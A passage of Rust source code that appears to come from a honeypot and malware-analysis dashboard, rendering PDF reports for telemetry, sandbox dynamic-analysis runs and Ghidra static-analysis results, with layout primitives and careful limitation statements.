                x += text_width(Face::Sans, 7.6, 0.0, lead);
            }
            self.text(x, self.y, size, face, ink, value);
            x += text_width(face, size, 0.0, value) + 12.0;
        }
        self.y -= 6.0;
    }

    fn parameters(&mut self, data: &ReportData) {
        self.section("Report parameters and limitations");
        let filters =
            if data.filters.is_empty() { "none - executive overview".to_string() } else { data.filters.join("; ") };
        self.paragraph(&format!("Applied filters: {filters}"));
        self.paragraph("Data source: normalized in-memory dashboard telemetry and persistent operational alert state. Counts reflect the dashboard observation window, not an assertion that every historical Elasticsearch document is present.");
        self.paragraph("Limitations: honeypot interactions show hostile or suspicious activity directed at decoy services. GeoIP, ASN, provider, behavioral mappings, and risk scoring are contextual triage aids. They do not prove attribution, physical location, successful compromise, or impact to production systems.");
    }

    // -- artifact-report primitives, shared by the sandbox, Ghidra and
    // payload reports. `metric_grid` above is the telemetry report's fixed
    // eight figures.

    /// A variable-length row of figures. A print artifact has no hover to
    /// recover a cut value, so a long one is set smaller instead.
    fn variable_metric_grid(&mut self, metrics: &[(&str, String)]) {
        self.risk_metric_grid(None, metrics);
    }

    /// The same row, led by a risk figure: its level stands beside it as a
    /// label, as on the cover of the overview report, so that critical and
    /// high look the same in every report.
    fn risk_metric_grid(&mut self, risk: Option<Figure>, metrics: &[(&str, String)]) {
        let cells: Vec<Figure> = risk
            .into_iter()
            .chain(metrics.iter().map(|(label, value)| Figure { label, value: value.clone(), level: None }))
            .collect();
        self.figures(&cells);
    }

    /// A titled section of label/value rows with a hairline between them,
    /// skipping any row whose value is empty (a field the artifact never
    /// populated is omitted, not shown blank). The rows named in `recorded`
    /// hold a recorded value (a hash, a file name as it was sent): theirs
    /// stands on tape, as wide as it is.
    fn key_values(&mut self, title: &str, rows: &[(&str, String)], recorded: &[&str]) {
        self.key_values_with_levels(title, rows, recorded, &[]);
    }

    /// The same rows; the value of a row named in `levels` is a level and
    /// stands as its label.
    fn key_values_with_levels(&mut self, title: &str, rows: &[(&str, String)], recorded: &[&str], levels: &[&str]) {
        debug_assert!(
            recorded.iter().all(|label| rows.iter().any(|(row, _)| row == label)),
            "a recorded label names no row of {title}"
        );
        let t = self.theme;
        self.section(title);
        let value_x = MARGIN + 150.0;
        let value_width = CONTENT - 150.0;
        for (label, value) in rows.iter().filter(|(_, value)| !value.trim().is_empty()) {
            if recorded.contains(label) {
                let lines = wrap_recorded(value_width - 2.0 * TAPE_PAD_X, value);
                let widest = lines.iter().map(|line| text_width(Face::Mono, TAPE_SIZE, 0.0, line)).fold(0.0, f64::max);
                self.ensure(lines.len().min(3) as f64 * TAPE_LINE + 2.0 * TAPE_PAD_Y + 9.0);
                self.y -= 4.0;
                self.text(MARGIN, self.y - TAPE_PAD_Y - TAPE_LINE + 3.0, 8.0, Face::Sans, t.ink_soft, label);
                self.tape(value_x, (widest + 2.0 * TAPE_PAD_X).min(value_width), &lines);
                self.y -= 4.5;
            } else {
                let lines = wrap_text(Face::Sans, 8.6, value_width, value);
                let height = (lines.len() as f64 * 11.0 + 9.0).max(20.0);
                self.ensure(height);
                let top = self.y;
                self.text(MARGIN, top - 13.0, 8.0, Face::Sans, t.ink_soft, label);
                if levels.contains(label) && lines.len() == 1 {
                    self.label(value_x, top - 13.0, value);
                } else {
                    for (index, line) in lines.iter().enumerate() {
                        self.text(value_x, top - 13.0 - index as f64 * 11.0, 8.6, Face::Sans, t.ink, line);
                    }
                }
                self.y -= height;
            }
            self.rule(MARGIN, self.y, CONTENT, 0.5, t.rule);
        }
        self.y -= 10.0;
    }

    /// Added/removed entries between two snapshots (the sockets before and
    /// after a run): recorded rows, so on tape.
    fn difference(&mut self, title: &str, note: &str, added: &[String], removed: &[String]) {
        // The heading stays with the first rows of what was added or removed.
        self.ensure(SECTION_HEIGHT + 19.0 + 16.0 + 2.0 * TAPE_PAD_Y + 3.0 * TAPE_LINE);
        self.section(title);
        self.paragraph(note);
        if added.is_empty() && removed.is_empty() {
            self.paragraph("No added or removed entries were observed.");
            return;
        }
        self.recorded(&format!("Added ({})", added.len()), added, 100);
        self.recorded(&format!("Removed ({})", removed.len()), removed, 100);
    }

    // -- drawing primitives --

    /// One run of text at `at` (x, baseline). `tracking` is the letter spacing in em.
    fn put(&mut self, at: (f64, f64), size: f64, face: Face, color: PdfRgb, tracking: f64, value: &str) {
        let font = PdfFontHandle::External(self.fonts[face as usize].clone());
        let value = printable(face, value);
        self.push(Op::StartTextSection);
        self.push(Op::SetFont { font, size: Pt(size as f32) });
        self.push(Op::SetFillColor { col: color.to_color() });
        // Letter spacing stays set until it is changed, so every text says its own.
        self.push(Op::SetCharacterSpacing { multiplier: (tracking * size) as f32 });
        self.push(Op::SetTextCursor { pos: PrintPoint { x: Pt(at.0 as f32), y: Pt(at.1 as f32) } });
        self.push(Op::ShowText { items: vec![TextItem::Text(value.to_string())] });
        self.push(Op::EndTextSection);
    }

    fn text(&mut self, x: f64, y: f64, size: f64, face: Face, color: PdfRgb, value: &str) {
        self.put((x, y), size, face, color, 0.0, value);
    }

    /// Text that ends at `right`.
    fn text_right(&mut self, right: f64, y: f64, size: f64, face: Face, color: PdfRgb, value: &str) {
        self.put((right - text_width(face, size, 0.0, value), y), size, face, color, 0.0, value);
    }

    /// A title or a figure: semibold, set a little tighter.
    fn heading(&mut self, x: f64, y: f64, size: f64, color: PdfRgb, value: &str) {
        self.put((x, y), size, Face::Bold, color, HEADING_TRACKING, value);
    }

    /// A level as a label on the line `baseline`: filled for critical,
    /// tinted for high, ink on sunk paper for the rest.
    fn label(&mut self, x: f64, baseline: f64, level: &str) {
        let t = self.theme;
        let (ground, ink) = match level_weight(level) {
            Weight::Critical => (t.alarm, t.on_alarm),
            Weight::High => (t.alarm_soft, t.alarm),
            Weight::Plain => (t.paper_sunk, t.ink_soft),
        };
        self.rect(x, baseline - 3.2, label_width(level), 12.0, ground);
        self.text(x + LABEL_PAD, baseline, LABEL_SIZE, Face::Bold, ink, level);
    }

    fn rect(&mut self, x: f64, y: f64, width: f64, height: f64, color: PdfRgb) {
        self.push(Op::SetFillColor { col: color.to_color() });
        self.push(Op::DrawRectangle {
            rectangle: PrintRect {
                x: Pt(x as f32),
                y: Pt(y as f32),
                width: Pt(width as f32),
                height: Pt(height as f32),
                mode: Some(PaintMode::Fill),
                winding_order: None,
            },
        });
    }

    /// A rule, drawn as the thin area it is: from `(x, y)`, `width` to the
    /// right and `height` up.
    fn rule(&mut self, x: f64, y: f64, width: f64, height: f64, color: PdfRgb) {
        self.rect(x, y, width, height, color);
    }

    /// The mark: the letter A cut out of ink on the marker's yellow, the
    /// shapes of the dashboard's `brand/verbatim/apiary-mark.svg`.
    fn mark(&mut self, x: f64, y: f64, size: f64) {
        let t = self.theme;
        self.rect(x, y, size, size, t.mark);
        let points = MARK_LETTER
            .iter()
            .map(|(px, py)| LinePoint {
                p: PrintPoint { x: Pt((x + px / 24.0 * size) as f32), y: Pt((y + (24.0 - py) / 24.0 * size) as f32) },
                bezier: false,
            })
            .collect();
        self.push(Op::SetFillColor { col: t.on_mark.to_color() });
        self.push(Op::DrawPolygon {
            polygon: Polygon {
                rings: vec![PolygonRing { points }],
                mode: PaintMode::Fill,
                winding_order: WindingOrder::NonZero,
            },
        });
    }

    /// Pages laid out so far, counting the one being drawn.
    fn page_count(&self) -> usize {
        self.pages.len() + usize::from(self.page_started)
    }

    /// Finishes the current page, appends the footer to every page now that
    /// the total count is known, and serializes the document.
    fn finish(mut self) -> Vec<u8> {
        if self.page_started {
            self.pages.push(std::mem::take(&mut self.ops));
        }
        let t = self.theme;
        let footer_left =
            if self.footer_left.is_empty() { default_pdf_branding().footer_left } else { self.footer_left.clone() };
        let pages = std::mem::take(&mut self.pages);
        let page_count = pages.len();
        let mut pdf_pages = Vec::with_capacity(page_count);
        for (index, ops) in pages.into_iter().enumerate() {
            self.ops = ops;
            self.rule(MARGIN, 42.0, CONTENT, 0.5, t.rule);
            self.text(MARGIN, 28.0, 7.5, Face::Sans, t.ink_soft, &footer_left);
            let page = format!("Page {} of {page_count}", index + 1);
            self.text_right(PDF_PAGE_WIDTH - MARGIN, 28.0, 7.5, Face::Sans, t.ink_soft, &page);
            pdf_pages.push(PrintPdfPage::new(
                Mm::from(Pt(PDF_PAGE_WIDTH as f32)),
                Mm::from(Pt(PDF_PAGE_HEIGHT as f32)),
                std::mem::take(&mut self.ops),
            ));
        }
        self.doc.with_pages(pdf_pages);
        let mut warnings = Vec::new();
        self.doc.save(&PdfSaveOptions::default(), &mut warnings)
    }
}

/// The letter of the mark, in the 24-unit square of its SVG (y down).
const MARK_LETTER: [(f64, f64); 7] =
    [(3.6, 20.5), (9.9, 3.5), (14.1, 3.5), (20.4, 20.5), (16.3, 20.5), (12.0, 8.3), (7.7, 20.5)];

const LABEL_SIZE: f64 = 7.2;
const LABEL_PAD: f64 = 4.0;

fn label_width(level: &str) -> f64 {
    text_width(Face::Bold, LABEL_SIZE, 0.0, level) + 2.0 * LABEL_PAD
}

fn first_non_empty<'a>(values: &[&'a str], fallback: &'a str) -> &'a str {
    values.iter().copied().find(|v| !v.is_empty()).unwrap_or(fallback)
}

/// Caps a bounded-report list of our own statements at `limit` entries,
/// noting the omission rather than silently dropping it.
fn limit_strings(values: &[String], limit: usize) -> Vec<String> {
    if values.len() <= limit {
        return values.to_vec();
    }
    let mut out = values[..limit].to_vec();
    out.push(format!("... {} additional entries omitted from this bounded report", values.len() - limit));
    out
}

/// Keeps the designer's ordering but anchors the cover at the start and the
/// parameters section at the end when selected.
fn normalize_report_elements(elements: &[String]) -> Vec<String> {
    let mut body = Vec::new();
    let (mut has_cover, mut has_parameters) = (false, false);
    for element in elements {
        match element.as_str() {
            ELEMENT_COVER => has_cover = true,
            ELEMENT_PARAMETERS => has_parameters = true,
            _ => body.push(element.clone()),
        }
    }
    let mut out = Vec::new();
    if has_cover {
        out.push(ELEMENT_COVER.to_string());
    }
    out.extend(body);
    if has_parameters {
        out.push(ELEMENT_PARAMETERS.to_string());
    }
    out
}

/// Renders a report from an already-assembled dataset: the public entry
/// point every caller (Reports studio definitions, the one-click
/// payload/sandbox/ghidra reports once those land) drives the writer
/// through, exactly the sections the operator selected.
pub fn render_report_pdf(
    data: &ReportData,
    theme: PdfTheme,
    branding: PdfBranding,
    elements: &[String],
    appendix_limit: i64,
) -> Vec<u8> {
    let mut writer = PdfReportWriter::new(theme, branding.with_defaults());
    draw_report_elements(&mut writer, data, elements, appendix_limit, |_, _| {});
    writer.finish()
}

/// Where one selected element landed in the laid-out document.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ElementPlacement {
    pub id: String,
    /// Pages the element touches; 0 when it draws nothing (an empty table
    /// is skipped by the renderer).
    pub pages: usize,
}

/// The page count and per-element placement the PDF for this dataset would
/// have (#3524). Runs the very same drawing code as `render_report_pdf`
/// (`draw_report_elements`), then stops before serialising, so a preview's
/// page numbers cannot drift from the generated document's.
pub fn report_layout(
    data: &ReportData,
    theme: PdfTheme,
    branding: PdfBranding,
    elements: &[String],
    appendix_limit: i64,
) -> (usize, Vec<ElementPlacement>) {
    let mut writer = PdfReportWriter::new(theme, branding.with_defaults());
    let mut placements = Vec::new();
    draw_report_elements(&mut writer, data, elements, appendix_limit, |id, w| {
        let before = w.watch_start;
        let after = (w.page_count(), w.y);
        let pages = if after == before {
            0
        } else {
            // Pages from where the element began to where it ended; when it
            // broke to a fresh page before drawing anything, the page it
            // started on is not one of its own.
            let started_on_fresh_page = w.break_untouched == Some(true);
            (after.0 - before.0 + 1).saturating_sub(usize::from(started_on_fresh_page)).max(1)
        };
        placements.push(ElementPlacement { id: id.to_string(), pages });
    });
    (writer.page_count(), placements)
}

/// The one element loop both the PDF and its layout run through.
/// `after_element` is called after each element with its id.
fn draw_report_elements(
    writer: &mut PdfReportWriter,
    data: &ReportData,
    elements: &[String],
    appendix_limit: i64,
    mut after_element: impl FnMut(&str, &PdfReportWriter),
) {
    writer.new_page();
    for element in normalize_report_elements(elements) {
        writer.begin_element();
        match element.as_str() {
            ELEMENT_COVER => writer.cover(data),
            ELEMENT_METRICS => {
                writer.section("Executive summary");
                writer.metric_grid(&data.summary);
            }
            ELEMENT_ASSESSMENT => {
                writer.section("Assessment");
                let text = format!(
                    "Overall triage score: {}/100 ({}). This deterministic score prioritizes alert volume, severity, payload observations, sensor spread, commands, and open operational alerts; it is not an attribution or compromise verdict.",
                    data.summary.risk_score,
                    data.summary.risk_level.to_uppercase()
                );
                writer.paragraph(&text);
            }
            ELEMENT_FINDINGS => writer.bullets("Key findings", &data.findings),
            ELEMENT_RECOMMENDATIONS => writer.bullets("Recommended actions", &data.recommendations),
            ELEMENT_TOP_SENSORS => writer.top_table("Top sensors", "Sensor", &data.top_sensors, false),
            ELEMENT_TOP_SOURCES => writer.top_table("Top source addresses", "Source IP", &data.top_sources, true),
            ELEMENT_TOP_SIGNATURES => writer.top_table("Top alert signatures", "Signature", &data.top_signatures, false),
            ELEMENT_TOP_ASNS => writer.top_table("Top autonomous systems", "ASN / organization", &data.top_asns, false),
            ELEMENT_TOP_COUNTRIES => writer.top_table("Top countries", "Country", &data.top_countries, false),
            ELEMENT_TOP_PORTS => writer.top_table("Top destination ports", "Port", &data.top_ports, true),
            ELEMENT_OPERATIONAL_ALERTS => writer.operational_alerts(&data.operational_alerts),
            ELEMENT_EVENT_APPENDIX => writer.event_appendix(&data.events, appendix_limit),
            ELEMENT_PARAMETERS => writer.parameters(data),
            _ => {}
        }
        after_element(&element, writer);
    }
}

// ---------------------------------------------------------------------------
// Artifact-scoped reports (sandbox_pdf.go / payload_pdf.go / ghidra_pdf.go):
// one referenced artifact rendered as its own themed/branded PDF, rather
// than the generic telemetry report above. Each takes the already-fetched
// raw ES document(s) — working off `&Value` directly rather than a fully
// typed struct per artifact, matching this crate's established posture for
// producer-controlled JSON this deep (detail.rs's summarize_cape_report
// takes the same approach) — and is otherwise pure, same contract as
// render_report_pdf: reports_api.rs does the fetching, these do the
// rendering.

fn v_str(value: &Value) -> String {
    value.as_str().unwrap_or("").to_string()
}

fn v_bool_str(value: &Value) -> String {
    value.as_bool().map(|b| b.to_string()).unwrap_or_default()
}

fn v_i64(value: &Value) -> i64 {
    value.as_i64().unwrap_or(0)
}

fn v_i64_str(value: &Value) -> String {
    value.as_i64().map(|n| n.to_string()).unwrap_or_default()
}

fn v_f64(value: &Value) -> f64 {
    value.as_f64().unwrap_or(0.0)
}

fn v_strings(value: &Value) -> Vec<String> {
    value.as_array().into_iter().flatten().filter_map(|item| item.as_str().map(str::to_string)).collect()
}

fn slash_join(values: &[String]) -> String {
    values.iter().filter(|v| !v.is_empty()).cloned().collect::<Vec<_>>().join(" / ")
}

fn render_windows_forensics(writer: &mut PdfReportWriter, forensics: &Value) {
    writer.key_values(
        "Windows PE forensics",
        &[
            ("Format / machine", slash_join(&[v_str(&forensics["pe_type"]), v_str(&forensics["machine"])])),
            ("Execution mode", v_str(&forensics["execution_mode"])),
            ("Compile timestamp", v_str(&forensics["compile_timestamp"])),
            ("Entry point", v_i64_str(&forensics["entry_point"])),
            ("Image base", v_i64_str(&forensics["image_base"])),
            ("Import hash", v_str(&forensics["imp_hash"])),
            ("Embedded signature", v_bool_str(&forensics["signature_present"])),
        ],
        &["Import hash"],
    );
    let imports: Vec<String> = forensics["imports"]
        .as_array()
        .into_iter()
        .flatten()
        .map(|item| format!("{}: {}", v_str(&item["dll"]), limit_strings(&v_strings(&item["symbols"]), 30).join(", ")))
        .collect();
    writer.recorded("Imported libraries and symbols", &imports, 80);
    let mut suspicious: Vec<String> = forensics["suspicious_imports"]
        .as_object()
        .into_iter()
        .flatten()
        .map(|(key, values)| format!("{key}: {}", v_strings(values).join(", ")))
        .collect();
    suspicious.sort();
    writer.recorded("Suspicious Windows API imports", &suspicious, 60);
    writer.bullets("Parser warnings", &limit_strings(&v_strings(&forensics["warnings"]), 40));
}

fn sandbox_risk_text(s: &Value) -> String {
    match sandbox_risk_parts(s) {
        Some((score, level)) => format!("{score} ({level})"),
        None => "Assessment unavailable".into(),
    }
}

/// The score and the level of a run that was assessed, apart: in a
/// sentence they are written together, as a figure the level is a label.
fn sandbox_risk_parts(s: &Value) -> Option<(String, String)> {
    crate::run_viewer::sandbox_assessment(s)
        .map(|(score, _)| (format!("{score}/100"), first_non_empty(&[&v_str(&s["risk_level"])], "not rated").to_uppercase()))
}

fn sandbox_risk_figure(s: &Value) -> Figure<'static> {
    match sandbox_risk_parts(s) {
        Some((score, level)) => Figure { label: "Dynamic risk", value: score, level: Some(level) },
        None => Figure { label: "Dynamic risk", value: "Assessment unavailable".into(), level: None },
    }
}

/// Renders one sandbox dynamic-analysis run, ported from sandbox_pdf.go's
/// renderThemedSandboxReportPDF. `doc` is detail::sandbox_run's response
/// (the raw sandbox-analysis-v1 `_source`, both the promoted top-level
/// fields and the full nested `sandbox` object).
///
/// One gap from Go: sandbox_pdf.go's "Process difference" section (added/
/// removed process rows between pre/post-execution snapshots) has no
/// equivalent here — this tier's sandbox-analysis-v1 documents carry
/// sockets_before/sockets_after but no processes_before/processes_after
/// snapshot pair (confirmed against a live document), so there is nothing
/// to diff. "Sockets difference", which does have real data, is computed
/// from sockets_before/after and rendered in full.
pub fn render_sandbox_pdf(doc: &Value, generated: chrono::DateTime<chrono::Utc>, theme: PdfTheme, branding: PdfBranding) -> Vec<u8> {
    let branding = branding.with_defaults();
    let s = &doc["sandbox"];
    let job = v_str(&s["job"]);
    let sha256 = v_str(&s["sha256"]);
    let mut writer = PdfReportWriter::new(theme, branding);
    writer.new_page();
    let data = ReportData {
        generated,
        title: "Sandbox Dynamic Analysis Report".to_string(),
        scope: format!("{job} | SHA-256 {sha256}"),
        summary: ReportSummary {
            first_seen: first_non_empty(&[&v_str(&s["started_at"]), &v_str(&s["requested_at"])], "").to_string(),
            last_seen: v_str(&s["completed_at"]),
            ..Default::default()
        },
        ..Default::default()
    };
    writer.cover(&data);

    let risk = sandbox_risk_text(s);
    let run_status = v_str(&s["run_status"]);
    let net = &s["network_summary"];
    writer.section("Run assessment");
    writer.risk_metric_grid(Some(sandbox_risk_figure(s)), &[
        ("Run status", first_non_empty(&[&run_status], "unknown").to_uppercase()),
        ("Duration", format!("{:.1} seconds", v_f64(&s["duration_seconds"]))),
        ("Guest started", v_bool_str(&s["guest_started"])),
        ("Sockets before", v_strings(&s["sockets_before"]).len().to_string()),
        ("Sockets after", v_strings(&s["sockets_after"]).len().to_string()),
        ("DNS names", v_strings(&net["dns_queries"]).len().to_string()),
        ("Changed files", v_strings(&s["changed_files"]).len().to_string()),
    ]);
    let assessment = if !run_status.is_empty() && run_status != "completed" {
        "Analysis did not run to completion. Empty evidence sections indicate an infrastructure or execution failure and must not be interpreted as a clean payload result.".to_string()
    } else if crate::run_viewer::sandbox_assessment(s).is_none() {
        "The sandbox supplied no valid risk score. Review the recorded evidence before drawing a verdict.".to_string()
    } else {
        format!(
            "The sandbox reported a dynamic risk score of {risk} for the selected {} path. Review the evidence sections before drawing a verdict.",
            first_non_empty(&[&v_str(&s["analysis_path"])], "sandbox analysis"),
        )
    };
    writer.paragraph(&assessment);

    writer.key_values(
        "Sample and execution identity",
        &[
            ("SHA-256", sha256.clone()),
            ("SHA-1", v_str(&s["hashes"]["sha1"])),
            ("MD5", v_str(&s["hashes"]["md5"])),
            ("Capture name", v_str(&s["capture_name"])),
            ("Source", v_str(&s["source"])),
            ("File type", v_str(&s["file_type"])),
            ("Classification", slash_join(&[v_str(&s["classification"]["label"]), v_str(&s["classification"]["code"])])),
            ("Platform / category", slash_join(&[v_str(&s["platform"]), v_str(&s["classification"]["category"])])),
            ("Selected analysis path", first_non_empty(&[&v_str(&s["analysis_path"]), &v_str(&s["classification"]["analysis_path"])], "").to_string()),
            ("Execution mode", v_str(&s["execution_mode"])),
            ("Exit status", v_str(&s["exit_status"])),
        ],
        &["SHA-256", "SHA-1", "MD5", "Capture name"],
    );
    let infra_evidence: Vec<String> =
        [v_str(&s["failure_reason"]), v_str(&s["timeout_reason"])].into_iter().filter(|v| !v.is_empty()).collect();
    if !infra_evidence.is_empty() {
        writer.recorded("Infrastructure failure evidence", &infra_evidence, usize::MAX);
    }

    let sockets_before = v_strings(&s["sockets_before"]);
    let sockets_after = v_strings(&s["sockets_after"]);
    let added: Vec<String> = sockets_after.iter().filter(|v| !sockets_before.contains(v)).cloned().collect();
    let removed: Vec<String> = sockets_before.iter().filter(|v| !sockets_after.contains(v)).cloned().collect();
    writer.difference(
        "Sockets difference",
        "Socket rows added or removed between pre- and post-execution snapshots.",
        &added,
        &removed,
    );

    writer.section("Network and DNS evidence");
    writer.variable_metric_grid(&[
        ("Host packets", v_i64_str(&net["packets"])),
        ("Host bytes", v_i64_str(&net["bytes"])),
        ("Guest packets", v_i64_str(&net["guest_packets"])),
        ("Guest PCAP bytes", v_i64_str(&net["guest_pcap_bytes"])),
    ]);
    writer.recorded("Captured DNS names", &v_strings(&net["dns_queries"]), 80);
    writer.recorded("Network attempts", &v_strings(&net["attempts"]), 80);
    writer.recorded("Host capture events", &v_strings(&net["events"]), 60);
    writer.recorded("Guest capture events", &v_strings(&net["guest_events"]), 60);

    let techniques: Vec<String> = s["techniques"]
        .as_array()
        .into_iter()
        .flatten()
        .map(|item| format!("{} {} - {}", v_str(&item["id"]), v_str(&item["name"]), v_str(&item["evidence"])).trim().to_string())
        .collect();
    if !techniques.is_empty() {
        writer.bullets("ATT&CK behavior mapping", &limit_strings(&techniques, 60));
    }
    writer.recorded("Changed files", &v_strings(&s["changed_files"]), 100);
    let syscalls: Vec<String> = s["top_syscalls"]
        .as_array()
        .into_iter()
        .flatten()
        .map(|item| format!("{} - {} calls", v_str(&item["name"]), v_i64(&item["count"])))
        .collect();
    if !syscalls.is_empty() {
        writer.recorded("Top system calls", &syscalls, 50);
    }

    if s["windows_forensics"].as_object().is_some_and(|object| !object.is_empty()) {
        render_windows_forensics(&mut writer, &s["windows_forensics"]);
    }

    writer.ensure(150.0);
    writer.section("Evidence access and limitations");
    writer.paragraph("The administrator dashboard provides the sanitized JSON result and, when retained, host PCAP, guest PCAP, and a bounded diagnostics bundle. Use the SHA-256 on the result page to open the corresponding VirusTotal file record.");
    writer.paragraph("Dynamic analysis records what this bounded isolated run observed. Missing evidence is not proof of benign behavior. Emulation, guest time limits, environment checks, unsupported formats, encrypted traffic, and delayed execution can reduce visibility. Risk scoring and ATT&CK mappings are deterministic triage aids, not attribution or a compromise verdict.");
    writer.finish()
}

/// Renders one Ghidra static-analysis result, ported from ghidra_pdf.go's
/// renderThemedGhidraReportPDF. `doc` is detail::ghidra_run's response
/// (the raw ghidra-analysis-v1 `_source`, still under its own `ghidra`
/// wrapper key — unwrapped here, not by the caller, so the same document
/// detail.rs already hands the frontend straight through works here too).
///
/// One gap from Go: ghidraResult.IOCCorrelation (FLOSS-decoded strings
/// cross-referenced against Windows-sandbox runs of the same SHA-256) has
/// no equivalent field on this tier's ghidra-analysis-v1 documents
/// (confirmed against a live document: no ioc_correlation key) — that
/// cross-referencing is computed by ghidra.go at read time from a separate
/// sandbox-run lookup this port's ghidra worker/detail route doesn't
/// perform. Omitted rather than guessed at.
pub fn render_ghidra_pdf(doc: &Value, generated: chrono::DateTime<chrono::Utc>, theme: PdfTheme, branding: PdfBranding) -> Vec<u8> {
    let branding = branding.with_defaults();
    let g = &doc["ghidra"];
    let sha256 = v_str(&g["sha256"]);
    let exit_status = v_str(&g["exit_status"]);
    let mut writer = PdfReportWriter::new(theme, branding);
    writer.new_page();
    let data = ReportData {
        generated,
        title: "Ghidra Static Analysis Report".to_string(),
        scope: format!("SHA-256 {sha256}"),
        summary: ReportSummary {
            first_seen: first_non_empty(&[&v_str(&g["requested_at"]), &v_str(&g["started_at"])], "").to_string(),
            last_seen: v_str(&g["completed_at"]),
            ..Default::default()
        },
        ..Default::default()
    };
    writer.cover(&data);

    let functions = g["functions"].as_array().cloned().unwrap_or_default();
    let strings_list = v_strings(&g["strings"]);
    let imports = v_strings(&g["imports"]);

    writer.section("Analysis assessment");
    let assessment = if exit_status == "error" || v_str(&g["completed_at"]).is_empty() {
        "Analysis did not complete successfully. Empty evidence sections indicate an infrastructure or execution failure and must not be interpreted as a clean payload result.".to_string()
    } else {
        format!(
            "Headless decompilation completed: {} function(s), {} string(s), and {} import(s) recovered. Review the evidence sections below before drawing a verdict.",
            functions.len(),
            strings_list.len(),
            imports.len(),
        )
    };
    writer.paragraph(&assessment);

    if !g["ai_triage"].is_null() {
        let triage = &g["ai_triage"];
        writer.key_values_with_levels(
            "AI triage",
            &[
                ("Family guess", v_str(&triage["family_guess"])),
                ("Risk level", first_non_empty(&[&v_str(&triage["risk_level"])], "not rated").to_uppercase()),
                ("Model", v_str(&triage["model"])),
                ("Evidence shown to model", v_str(&triage["evidence_shown"])),
            ],
            &[],
            &["Risk level"],
        );
        writer.bullets("Behaviors noted", &limit_strings(&v_strings(&triage["behaviors"]), 40));
    }

    writer.key_values(
        "Sample identity",
        &[
            ("SHA-256", sha256.clone()),
            ("Exit status", exit_status.clone()),
            ("Requested", v_str(&g["requested_at"])),
            ("Completed", v_str(&g["completed_at"])),
        ],
        &["SHA-256"],
    );
    let error = v_str(&g["error"]);
    if !error.is_empty() {
        writer.recorded("Failure evidence", &[error], usize::MAX);
    }

    if !g["lief"].is_null() {
        let l = &g["lief"];
        writer.key_values(
            "Structural info (lief)",
            &[
                ("Format", v_str(&l["format"])),
                ("Architecture", v_str(&l["architecture"])),
                ("Entry point", v_str(&l["entrypoint"])),
                ("Position-independent", v_bool_str(&l["is_pie"])),
                ("Sections", v_i64_str(&l["section_count"])),
                ("Stripped", v_bool_str(&l["stripped"])),
                ("Is DLL", v_bool_str(&l["is_dll"])),
                ("Compile timestamp", v_i64_str(&l["compile_timestamp"])),
            ],
            &[],
        );
        writer.recorded("Linked libraries", &v_strings(&l["libraries"]), 60);
    }

    writer.section("Functions, strings, and imports");
    writer.variable_metric_grid(&[
        ("Functions", functions.len().to_string()),
        ("Strings", strings_list.len().to_string()),
        ("Imports", imports.len().to_string()),
        ("Crypto constants", g["findcrypt"].as_array().map_or(0, Vec::len).to_string()),
    ]);
    let function_lines: Vec<String> = functions
        .iter()
        .map(|f| {
            let raw_name = v_str(&f["name"]);
            let name = first_non_empty(&[&raw_name], "(unnamed)");
            format!("{} {name} - {} ({} bytes)", v_str(&f["address"]), v_str(&f["signature"]), v_i64(&f["size"]))
        })
        .collect();
    writer.recorded(&format!("Functions ({})", functions.len()), &function_lines, 80);
    writer.recorded(&format!("Strings ({})", strings_list.len()), &strings_list, 100);
    writer.recorded(&format!("Imports ({})", imports.len()), &imports, 100);
    let findcrypt: Vec<String> = g["findcrypt"]
        .as_array()
        .into_iter()
        .flatten()
        .map(|item| format!("{}: {} ({})", v_str(&item["address"]), v_str(&item["algorithm"]), v_str(&item["constant"])))
        .collect();
    if !findcrypt.is_empty() {
        writer.bullets("Cryptographic constants", &limit_strings(&findcrypt, 60));
    }

    if !g["capa"].is_null() {
        writer.section("Capabilities (capa)");
        let capa = &g["capa"];
        let unsupported = v_str(&capa["unsupported"]);
        let capabilities = capa["capabilities"].as_array().cloned().unwrap_or_default();
        if !unsupported.is_empty() {
            writer.paragraph(&format!("capa declined this sample: {unsupported}"));
        } else if capabilities.is_empty() {
            writer.paragraph("No capabilities observed.");
        } else {
            let items: Vec<String> = capabilities
                .iter()
                .map(|c| format!("{} ({}) - {} match(es)", v_str(&c["name"]), v_str(&c["namespace"]), v_i64(&c["matches"])))
                .collect();
            writer.bullets(&format!("Capabilities ({})", capabilities.len()), &limit_strings(&items, 80));
            let attack: Vec<String> = capa["attack"]
                .as_array()
                .into_iter()
                .flatten()
                .map(|a| {
                    format!("{} {} - {} {}", v_str(&a["id"]), v_str(&a["tactic"]), v_str(&a["technique"]), v_str(&a["subtechnique"]))
                        .trim()
                        .to_string()
                })
                .collect();
            if !attack.is_empty() {
                writer.bullets("ATT&CK mapping", &limit_strings(&attack, 60));
            }
            let mbc: Vec<String> = capa["mbc"]
                .as_array()
                .into_iter()
                .flatten()
                .map(|m| {
                    format!("{} {} - {} {}", v_str(&m["id"]), v_str(&m["objective"]), v_str(&m["behavior"]), v_str(&m["method"]))
                        .trim()
                        .to_string()
                })
                .collect();
            if !mbc.is_empty() {
                writer.bullets("Malware Behavior Catalog mapping", &limit_strings(&mbc, 60));
            }
        }
    }

    if !g["floss"].is_null() {
        writer.section("Deobfuscated strings (FLOSS)");
        let floss = &g["floss"];
        let unsupported = v_str(&floss["unsupported"]);
        if !unsupported.is_empty() {
            writer.paragraph(&format!("FLOSS declined this sample: {unsupported}"));
        } else {
            for (label, list_key, total_key) in [
                ("Static strings", "static_strings", "static_strings_total"),
                ("Stack strings", "stack_strings", "stack_strings_total"),
                ("Tight strings", "tight_strings", "tight_strings_total"),
                ("Decoded strings", "decoded_strings", "decoded_strings_total"),
            ] {
                let items = v_strings(&floss[list_key]);
                writer.recorded(&format!("{label} ({} of {})", items.len(), v_i64(&floss[total_key])), &items, 60);
            }
        }
    }

    if !g["fuzzy_hashes"].is_null() {
        let fh = &g["fuzzy_hashes"];
        writer.key_values(
            "Fuzzy hashes",
            &[
                ("ssdeep", first_non_empty(&[&v_str(&fh["ssdeep"]), &v_str(&fh["ssdeep_error"])], "").to_string()),
                ("TLSH", first_non_empty(&[&v_str(&fh["tlsh"]), &v_str(&fh["tlsh_error"])], "").to_string()),
            ],
            &["ssdeep", "TLSH"],
        );
    }

    let revdeck_answer = v_str(&g["revdeck"]["answer"]);
    if !revdeck_answer.is_empty() {
        writer.section("Rev·Deck assisted analysis");
        writer.key_values(
            "Run",
            &[
                ("Workflow", v_str(&g["revdeck"]["workflow"])),
